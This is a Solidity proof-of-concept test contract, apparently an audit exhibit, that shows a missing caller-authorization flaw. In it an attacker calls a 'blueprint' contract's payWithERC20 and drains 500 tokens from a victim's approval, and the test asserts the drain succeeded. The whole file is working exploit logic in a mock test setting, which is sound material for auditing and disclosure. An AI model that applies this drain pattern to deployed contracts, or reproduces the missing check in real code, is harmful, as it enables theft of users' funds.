// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        // Attacker registers as a worker (role-adjacent caller)
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        uint256 before = mockToken.balanceOf(ATTACKER);

        // Missing caller authorization: any caller can move victim's approved tokens
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 500e18, VICTIM, ATTACKER);

        uint256 afterBal = mockToken.balanceOf(ATTACKER);
        assertEq(afterBal - before, 500e18, "drain failed");
    }
}
